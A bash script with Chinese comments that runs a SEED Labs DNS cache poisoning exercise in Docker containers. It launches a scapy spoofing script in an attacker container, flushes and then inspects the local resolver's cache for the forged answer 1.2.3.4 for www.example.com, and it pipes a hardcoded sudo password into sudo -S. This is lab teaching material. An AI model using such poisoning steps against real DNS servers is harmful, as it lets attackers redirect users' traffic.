#!/bin/bash
D="sudo -S"
c() { printf 'dees\n' | $D docker exec "$@" 2>&1; }
d() { printf 'dees\n' | $D docker exec -d "$@" 2>&1; }

echo "=== 0. 攻击容器里有 scapy 吗"
c seed-attacker python3 -c "import scapy; print('scapy', scapy.__version__)" 2>&1 | tail -2

echo "=== 1. 网桥接口名"
IFACE=$(ip -br addr | awk '/10\.9\.0\.1\//{print $1; exit}')
echo "IFACE=$IFACE"
sed -i "s/br-xxxxxxxxxxxx/$IFACE/" /home/seed/lab13/local/volumes/spoof_dns_task*.py
grep -h IFACE /home/seed/lab13/local/volumes/spoof_dns_task2.py

echo "=== 2. 清缓存"
c local-dns-server-10.9.0.53 rndc flush

echo "=== 3. 在攻击容器里启动 Task2 投毒脚本（后台）"
d seed-attacker python3 /volumes/spoof_dns_task2.py
sleep 2
c seed-attacker pgrep -af spoof_dns_task2

echo "=== 4. 用户触发查询"
c user-10.9.0.5 dig www.example.com +short

echo "=== 5. 检查 DNS 缓存里有没有 1.2.3.4"
sleep 1
c local-dns-server-10.9.0.53 rndc dumpdb -cache
c local-dns-server-10.9.0.53 grep -n -B1 -A1 "1.2.3.4" /var/cache/bind/dump.db | head -8

echo "=== 6. 停掉攻击"
c seed-attacker pkill -f spoof_dns_task2

echo "=== 7. 再查一次（应该从缓存答 1.2.3.4）"
c user-10.9.0.5 dig www.example.com +short
echo "=== DONE"
